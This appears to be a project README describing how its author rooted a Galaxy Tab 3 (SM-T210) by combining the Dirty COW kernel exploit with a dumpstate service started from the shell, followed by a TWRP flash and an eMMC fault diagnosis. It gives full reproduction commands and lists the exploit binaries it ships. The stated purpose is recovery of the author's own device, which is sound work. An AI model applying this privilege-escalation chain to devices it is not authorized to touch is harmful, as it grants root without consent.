# SM-T210 (lt02wifi) — real root on Android 4.4.2, no Odin, no custom recovery

![Device](https://img.shields.io/badge/Device-Samsung%20Galaxy%20Tab%203%207.0%20SM--T210-blue)
![Android](https://img.shields.io/badge/Android-4.4.2%20KOT49H.T210XXBPA1-green)
![CVE](https://img.shields.io/badge/CVE--2016--5195-Dirty%20COW-red)
![SELinux](https://img.shields.io/badge/SELinux-Enforcing%20%E2%86%92%20unconfineddomain-orange)
![TWRP](https://img.shields.io/badge/TWRP-2.8.1.0%20r5-brightgreen)
![License](https://img.shields.io/badge/License-MIT-lightgrey)

**Español:** [README.es.md](README.es.md) · **Site:** https://snat87-m.github.io/sm-t210-dirtycow-root/

---

A Galaxy Tab 3 7.0 WiFi on Android 4.4.2, build `user_low_ship`, SELinux *Enforcing*,
bootloader locked and no root. Odin reported `RES OK` on every flash and nothing ever
changed. This repo is how we got **`uid=0` anyway** — in RAM, from `adb shell`, without
touching a single partition — plus the TWRP build and the proof that the eMMC, not the
bootloader, was the thing refusing to write.

Two ideas make it work:

1. **Dirty COW** rewrites `/system/bin/dumpstate` in the page cache.
2. **`setprop ctl.start dumpstate`** — the `init` binary's `control_perms[]` table lets
   `AID_SHELL` start that service, `service dumpstate` has no `user` line, and there is
   **no `type_transition init → dumpstate_exec`**, so the process stays in
   `u:r:init:s0`… which is part of `unconfineddomain`, which is allowed to write
   `dev_type:blk_file`.

## TL;DR

| | |
|---|---|
**Device** | Samsung Galaxy Tab 3 7.0 WiFi · `SM-T210` · `lt02wifi` · Marvell PXA988 |
**Firmware** | `KOT49H.T210XXBPA1` · kernel `3.4.5-6996401` · `user_low_ship` |
**Root** | ✅ `uid=0`, domain `u:r:init:s0`, nothing flashed |
**Recovery** | ✅ TWRP 2.8.1.0 built against the exact stock kernel |
**Flashing a ROM** | ❌ impossible on this unit: the eMMC no longer programs blocks |

## The chain

```
┌──────────────────────────────────────────────────────────────────────┐
│ 1. dirtycow3 (CVE-2016-5195)                                         │
│    two-thread race: madvise(MADV_DONTNEED) + write(/proc/self/mem)   │
│    target: /system/bin/dumpstate   (50,516 B, 0755, real binary)     │
└───────────────────────────────┬──────────────────────────────────────┘
                                │  page rewritten in the page cache
┌───────────────────────────────▼──────────────────────────────────────┐
│ 2. setprop ctl.start dumpstate                                       │
│    init's control_perms[] lets AID_SHELL control this service        │
└───────────────────────────────┬──────────────────────────────────────┘
                                │  init forks and execs as root
┌───────────────────────────────▼──────────────────────────────────────┐
│ 3. service dumpstate  →  no `user` line  →  uid 0                    │
│    no type_transition init → dumpstate_exec                          │
│    ⇒ the process stays in u:r:init:s0                                │
└───────────────────────────────┬──────────────────────────────────────┘
                                │  init ∈ unconfineddomain
┌───────────────────────────────▼──────────────────────────────────────┐
│ 4. allow unconfineddomain dev_type:blk_file write                    │
│    type block_device, dev_type  ⇒  /dev/block/mmcblk0p10 is writable │
└──────────────────────────────────────────────────────────────────────┘
```

Actual payload output from the device:

```
ctx=u:r:init:s0
euid=0
img_fd=3
p10_fd=4
escritos=7294976
FIN
```

## Why it works

On Android 4.4, property permissions are **not** decided by SELinux. `init` ships a
hardcoded `property_perms[]` table that compares the **uid** of the caller — which is why
`setprop persist.sys.*` fails as `shell` even though `shell` is `unconfineddomain`. The
blocker is the uid, not the policy.

`check_control_perms()` is different: it consults `control_perms[]`, where `dumpstate` is
whitelisted for `AID_SHELL`. So **the shell can start a root service**. And because
`service dumpstate` declares no `user` and no transition, the child inherits `init`'s
context, which is unconfined.

The practical lesson for this firmware: the interesting attack surface is not the system
properties, it is **the `disabled` services that `shell` is allowed to start**.

## Reproduce

```bash
# 1. tools
adb push dist/dirtycow3_arm /data/local/tmp/dirtycow3
adb push dist/root_exec    /data/local/tmp/root_exec
adb push dist/cmd.sh       /data/local/tmp/cmd.sh
adb shell chmod 755 /data/local/tmp/dirtycow3 /data/local/tmp/root_exec /data/local/tmp/cmd.sh

# 2. overwrite the binary in RAM and fire the service
adb shell /data/local/tmp/dirtycow3 /system/bin/dumpstate /data/local/tmp/root_exec 120
adb shell setprop ctl.stop dumpstate
adb shell setprop ctl.start dumpstate

# 3. collect the output (cmd.sh ran as root)
adb shell /system/bin/sleep 8
adb pull /data/local/tmp/cmd.out
```

`root_exec` runs `/system/bin/sh /data/local/tmp/cmd.sh` after `setuid(0)`; edit that
script to do whatever you need as root. Everything lives in **RAM** — the first reboot
restores `dumpstate`.

With root active, write the recovery:

```bash
adb push dist/recovery-TWRP-2.8.1.0-lt02wifi-r5.img /data/local/tmp/twrp.img
adb shell /data/local/tmp/dirtycow3 /system/bin/dumpstate /data/local/tmp/root_exec 120
adb shell setprop ctl.start dumpstate   # cmd.sh does: dd if=twrp.img of=/dev/block/mmcblk0p10
adb reboot recovery
```

> On a healthy unit this is the whole procedure. On ours the write lands in the block
> layer and never reaches the NAND — see below.

## Vectors that were ruled out (and the data that killed them)

| Vector | Why not |
|---|---|
`persist.sys.*`, `ro.*` via `setprop` | `property_perms[]` requires `AID_SYSTEM`, or the property is immutable |
`service.adb.root` → `restart adbd` | the trigger only exists in `init_charging.rc` and `lpm.rc`, not imported on a normal boot |
`/sbin/adbd` (root service, `class core`) | `ls /sbin` → *Permission denied*, cannot be `mmap`ed |
`core_pattern` | it is `core`, not `\|/system/bin/debuggerd` |
`/data/local.prop` | the `init` binary does not contain that string |
`run-as` | `-rwxr-x--- root shell`, **no setuid bit** |
`service console /system/bin/sh` | gated on `ro.debuggable=1` |
`/system/bin/umount` (`exec` from init) | it is a symlink to `toolbox`; overwriting it breaks every applet |
`mainlog` / `radiolog` | run as `user radio`, no `blk_file` access |
`fsck_msdos` through vold | needs a microSD |
`sgdisk`, `mkdosfs` | not present in this firmware |

## eMMC diagnosis

The unit cannot take a recovery or a ROM because its storage is worn out:

| Test | Result |
|---|---|
CSD | `d02701320f5903fff6dbffef8e406000` → byte 14 = `0x60` → **`PERM_WRITE_PROTECT=1`** (healthy: `0x40`) |
Odin to p9/p10 | `RES OK`, `succeed 1`, contents **unchanged** (proven with marker payloads in `boot.img`) |
`dd` from root to p10 | 7,294,976 B written, immediate read-back has a different MD5 **and it changes between runs** |
Read-back speed | 4 KB in 21 ms (195 KB/s) vs 33 MB/s write → MMC driver retries |
`/data` | wiped on every reboot |

So: eMMC reball or board swap. The backups that matter are `p6` (EFS: IMEI/MAC) and
`p12` (NVM), and they are lost on the first reboot — pull them in the same boot.

## Layout

```
.build/   sources and helpers
          dirtycow{,2,3}.c   exploit variants (only the two-thread one wins)
          root_exec.c        payload that runs /data/local/tmp/cmd.sh as root
          root_payload{,2}.c dd payloads with read-back verification
          setprop2.c         direct property_service client (fallback)
          patch_ramdisk.py   cpio newc + boot image parser/rewriter
          build_r3.py build_r5.py build_marker.py build_odintest.py
dist/     ready-to-use artifacts
          dirtycow3_arm root_exec root_payload{,2} setprop2 su_payload
          cmd.sh cmd2.sh chunks.sh flash_twrp.sh norestore.sh
          recovery-TWRP-2.8.1.0-lt02wifi-r5.img   (7,294,976 B)
          SHA256SUMS.txt
docs/     landing page for GitHub Pages
AGENTS.md revision notes and the full diagnosis
```

## Credits & license

- **Dirty COW** — CVE-2016-5195, found by Phil Oester; technique write-ups by *timwr /
  cubeundcube* and the community reference PoC.
- **TWRP** — Team Win Recovery Project, GPLv3. The image in `dist/` is a build for
  `lt02wifi` that **embeds Samsung's stock kernel**; both keep their original licenses.
- **This repository** (scripts, payloads, docs) — MIT, see [LICENSE](LICENSE).

Work done on my own device for diagnostics and recovery. No device identity data is
included.
